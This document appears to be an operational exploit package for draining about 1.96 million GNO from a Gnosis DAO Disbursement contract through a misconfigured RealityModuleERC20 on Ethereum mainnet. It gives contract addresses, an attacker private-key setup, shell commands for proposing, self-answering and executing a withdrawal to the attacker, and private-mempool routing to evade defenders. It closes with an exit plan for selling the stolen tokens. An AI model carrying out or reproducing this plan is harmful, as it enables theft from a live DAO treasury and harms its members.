# EX-272 broadcast package — Gnosis DAO RealityModuleERC20 → Disbursement drain (Ethereum mainnet)

**Verdict: GO (capital_gated, confidence MEDIUM)**. This package is read-only by default.
Nothing here signs, sends, approves or moves funds unless you set `CONFIRM_BROADCAST=YES`
and provide your own `PRIVATE_KEY` in the environment on your own machine.

## Addresses (Ethereum mainnet, chain id 1)
- GNO token: `0x6810e776880C02933D47DB1b9fc05908e5386b96` (2,599 bytes, sha256 `a53b3852…078c5a`)
- Legacy Safe (3/5): `0x0DA0C3e52C977Ed3cBc641fF02DD271c3ED55aFe` (runtime 170 B)
- Enabled RealityModuleERC20 proxy: `0x0d70332CEB7F3C94b061cda48327891E3449A9E1` (45 B proxy → impl `0x6f628F0c3A3Ff75c39CF310901f10d79692Ed889`, 21,702 B, sha256 `3b1c6628…`)
- RealityETH_ERC20_v3_0 oracle: `0x33aA365A53a4c9bA777fB5F450901a8EEF73F0A9` (17,660 B, sha256 `d47070eb…`)
- Configured (broken) arbitrator: `0x5b7dD1E86623548AF054A4985F7fc8Ccbb554E2c` (RealityETH_v3_0, 16,917 B; no `requestArbitration(bytes32)` selector)
- Disbursement: `0xeC83f750adfe0e52A8b0DbA6eeB6be5Ba0beE535` (2,338 B, sha256 `6e0b1b58…`)
- Explorer: https://etherscan.io/address/0x0DA0C3e52C977Ed3cBc641fF02DD271c3ED55aFe , https://etherscan.io/address/0xeC83f750adfe0e52A8b0DbA6eeB6be5Ba0beE535

## Env vars (names only — never put secrets in files)
- `RPC_URL` — Ethereum mainnet archive RPC endpoint for dry-run/fork simulation (or `PRIVATE_RPC_URL` for broadcast). Do not commit a key-bearing URL.
- `PRIVATE_KEY` — hex private key of the attacker wallet (holds ≥ 100 GNO + gas). Read only from env by the Foundry script (`vm.envUint("PRIVATE_KEY")`), never printed.
- `PROPOSAL_ID` — optional; defaults to `gnosis-dao-legacy-disbursement-<block.timestamp>`.
- `PLAN_PATH` — optional; defaults `./plan.json`.
- `CONFIRM_BROADCAST` — must be exactly `YES` for live steps.
- `PRIVATE_RPC_URL` — private mempool endpoint (default `REDACTED`; fallback `https://rpc.mevblocker.io`).

## Step 0 — dry-run / preflight simulation (default, no key)
```bash
export RPC_URL="<your Ethereum mainnet archive RPC URL>"   # env only
./run.sh --dry-run
```
Runs `forge test --fork-url "$RPC_URL" --fork-block-number 26740042 -vv`.
Expected: **4/4 tests pass** (~22 s):
- `test_live_state_fresh_pin` — codehashes, Safe 3/5, module enabled, receiver=Safe, `calcMaxWithdraw=1950575.035342430162296113 GNO`, arbitrator lacks `requestArbitration`, Balancer Vault <100 GNO, Morpho 0 GNO, Uni V3 1% pool >100 GNO.
- `test_full_exploit_fresh_real_oracle` — real oracle question creation, 100 GNO YES answer, warp finalize+cooldown+1s, executes `withdraw(attacker, 1,961,375.035342430162296113 GNO)`, claims and withdraws 100 GNO winning bond. Exec gas ~211,519; full test gas ~968,974.
- `test_counter_answer_no_blocks_execution` — negative control: defender answers NO with 200 GNO; NO wins and `executeProposalWithIndex` reverts.
- `test_delimiter_injection_buildQuestion` — verifies 3-field delimiter injection in `buildQuestion`.

## Step 1 — propose + self-answer YES (requires ≥100 GNO + ~$1 gas)
Acquire 100 GNO first (e.g. Uniswap V3 1% GNO/WETH pool `0xa46466aD5507bE77Ff5aBDc27DF9dFeDA9bD7aee` exact-output quote at pin: 4.706052509249772376 WETH ≈ $7,237). If acquiring more or using an aggregator, re-quote.
```bash
export RPC_URL="<Ethereum mainnet RPC URL>"
export PRIVATE_KEY="<your 0x-prefixed private key>"   # never put in a file or command history if possible
./run.sh --broadcast-step1          # requires CONFIRM_BROADCAST=YES
```
or via private mempool:
```bash
export PRIVATE_RPC_URL="REDACTED"   # Flashbots Protect; fallback MEV Blocker https://rpc.mevblocker.io
export CONFIRM_BROADCAST=YES
./submit.sh step1
```
Script preflights chain id 1, codehashes, module enabled/owner/avatar/target/oracle/arbitrator/timeouts, Disbursement receiver/token, withdraw buffer ≤ 96 h vesting accrual, attacker GNO ≥ 100, writes `./plan.json` with `proposalId`, `questionHash`, `questionId`, `withdrawAmountWei`, `txHash`, `attacker`. Then approves GNO if needed, calls `module.addProposal(proposalId, txHashes)` and `oracle.submitAnswerERC20(questionId, 0x…01, 0, 100e18)`.

**Abort conditions:** any codehash/owner/oracle/arbitrator/minimumBond/timeout/receiver/balance mismatch, insufficient GNO, existing questionHash, chain != 1, or `CONFIRM_BROADCAST != YES`.

**Expected post-state:** oracle `getBond(questionId)=100e18`, `getFinalizeTS = T0 + 172800`; `ProposalQuestionCreated` event emitted; Safe still has module enabled.

## Step 2 — execute after finalize + cooldown (earliest T0 + 96 h + 1 s; expires T0 + 216 h)
Only if `oracle.resultFor(questionId)==1` (no higher counter-bond). If a counter-answer (e.g. 200 GNO NO) appears, **abort and accept loss of the 100 GNO bond** (worst case ~$7,237); do not escalate unless independently justified by your own exit valuation.
```bash
export RPC_URL="<Ethereum mainnet RPC URL>"
export PRIVATE_KEY="<same key>"
export CONFIRM_BROADCAST=YES
./submit.sh step2
```
Preflight checks: `questionIds[questionHash]==questionId`, `resultFor==1`, `getBond>=100e18`, `finalizeTs+172800 < now <= finalizeTs+604800`, `calcMaxWithdraw() >= withdrawAmountWei`, Disbursement GNO balance ≥ amount, tx not executed. Calls `module.executeProposalWithIndex(proposalId, txHashes, Disbursement, 0, withdraw(attacker, withdrawAmount), 0, 0)`. Expected result: `+1,961,375.035342… GNO` to attacker (less if executed later? No—amount fixed; later execution still same amount as long as vested max ≥ amount; max increases).

## Step 3 — reclaim 100 GNO bond (only if single clean YES answer; `getBond==100e18`)
```bash
export CONFIRM_BROADCAST=YES
./submit.sh step3
```
Calls `oracle.claimWinnings(questionId,[0],[attacker],[100e18],[1])` then `oracle.withdraw()`. Aborts if `getBond != 100e18` (i.e. any counter-answer history — build full history arrays from oracle logs manually).

## Private mempool route (Ethereum mainnet)
- **Primary: Flashbots Protect** `REDACTED` — set `PRIVATE_RPC_URL`; `submit.sh` runs `forge script … --rpc-url "$PRIVATE_RPC_URL" --broadcast --slow -vvvv`. Optionally send via Flashbots Protect / MEV Blocker `https://rpc.mevblocker.io`.
- Step 1 tx is safe to hide from watchers during inclusion; once `ProposalQuestionCreated` is public, defenders have the 48 h timeout to post a higher counter-bond or for the Safe 3/5 to disable the module / mark invalid. Step 2 execution pays the fixed `attacker` address, so a copycat calling it only pays gas to send you GNO; still submit privately to avoid MEV/revert races. Step 3 claim similarly only pays `attacker`.

## Rollback / exit plan
- If Step 1 reverts: only gas lost; no bond taken if `approve`/`addProposal`/answer tx reverted atomically. If approve lands but answer fails, bond not posted; re-run Step 1 with same/new proposal.
- If counter-answer appears during 48 h: do not execute; bond is lost to the winning answerer after resolution; stop (worst case ≈100 GNO = 4.706 WETH at pin, ~$7,237 + gas).
- If Step 2 fails after answer accepted: check `calcMaxWithdraw` vs committed `withdrawAmountWei` (buffer is 10,800 GNO below ~10,951 GNO accrual; should succeed at earliest window); if expired (>216 h), question cannot execute; bond can still be claimed if YES finalized — otherwise abandon.
- Exit: GNO is transferable ERC-20. On-chain direct pools are thin (~7.617 WETH total WETH across Uni V2/Sushi/Uni V3 GNO/WETH at pin); best observed aggregator quote is KyberSwap (`64.936 ETH` for 1.95M GNO, ~$99.9k, includes RFQ/prop-AMM/limit-order legs); CEX/OTC is unverified. Sell in chunks / use OTC if accessible; do not market-dump into thin pools without fresh quotes.
